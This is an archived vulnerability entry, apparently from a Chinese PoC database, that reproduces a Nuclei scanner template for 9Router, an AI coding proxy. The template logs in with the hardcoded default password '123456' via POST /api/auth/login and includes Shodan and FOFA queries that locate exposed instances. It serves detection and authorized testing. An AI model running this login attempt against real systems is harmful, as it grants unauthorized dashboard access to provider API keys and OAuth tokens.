---
title: '9router-default-login: 9Router - Default Login'
cve: ''
severity: 高危
type: ''
vendor: decolua
product: 9Router
published: '2026-07-31'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/decolua/9router-default-login.yaml
biupoc_url: https://poc.biu.life/ti/azhy2upRXk6gszCP3UlFtcTtoNHT1yAE39dQwyolCtdNUzoaQNWzQMju0XPNZ7iKRWTPi-oIjS8dNGoA
references:
- https://pentest-tools.com/vulnerabilities-exploits/9router-default-login_29463
- https://www.vulncheck.com/advisories/9router-before-remote-code-execution-via-default-password
- https://github.com/decolua/9router
- https://github.com/decolua/9router/blob/master/src/app/api/auth/login/route.js
- https://github.com/decolua/9router/blob/master/src/lib/auth/dashboardSession.js
- https://github.com/decolua/9router/blob/master/cli/README.md
- https://raw.githubusercontent.com/decolua/9router/master/.env.example
- https://github.com/decolua/9router/issues/2100
---

# 9router-default-login: 9Router - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/azhy2upRXk6gszCP3UlFtcTtoNHT1yAE39dQwyolCtdNUzoaQNWzQMju0XPNZ7iKRWTPi-oIjS8dNGoA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：9Router
- **收录日期**：2026-07-31
- **PoC 状态**：Public

## 描述

Detected 9Router AI coding proxy was using default credentials (password 123456). 9Router ships with a hardcoded initial password that grants full dashboard access including connected provider API keys, OAuth tokens, and model routing configuration.

## PoC

```yaml
id: 9router-default-login

info:
  name: 9Router - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected 9Router AI coding proxy was using default credentials (password 123456). 9Router ships with a hardcoded initial password that grants full dashboard access including connected provider API keys, OAuth tokens, and model routing configuration.
  reference:
    - https://github.com/decolua/9router
    - https://deepwiki.com/decolua/9router/13.1-authentication-and-token-issues
  metadata:
    verified: true
    max-request: 2
    vendor: decolua
    product: 9router
    shodan-query: http.html:"9Router"
    fofa-query: body="9Router"
  tags: default-login,9router,ai

variables:
  password: "123456"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        words:
          - '9Router'
        internal: true

  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "\"success\":true")'
          - 'contains(header, "auth_token=eyJ")'
        condition: and
# digest: 4a0a00473045022054caaf3e19a24794760a64df458b5fa11774aa46d7df52addb9d664f528fa88b022100cb69e34f59155992894aa17fb240d23260f24dacc09255df8999c9a6d29a7f89:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_9router-default-login-9router-default-login.yaml`](../../pocs/2026/2026_9router-default-login-9router-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/decolua/9router-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/9router-default-login_29463
- https://www.vulncheck.com/advisories/9router-before-remote-code-execution-via-default-password
- https://github.com/decolua/9router
- https://github.com/decolua/9router/blob/master/src/app/api/auth/login/route.js
- https://github.com/decolua/9router/blob/master/src/lib/auth/dashboardSession.js
- https://github.com/decolua/9router/blob/master/cli/README.md
- https://raw.githubusercontent.com/decolua/9router/master/.env.example
- https://github.com/decolua/9router/issues/2100
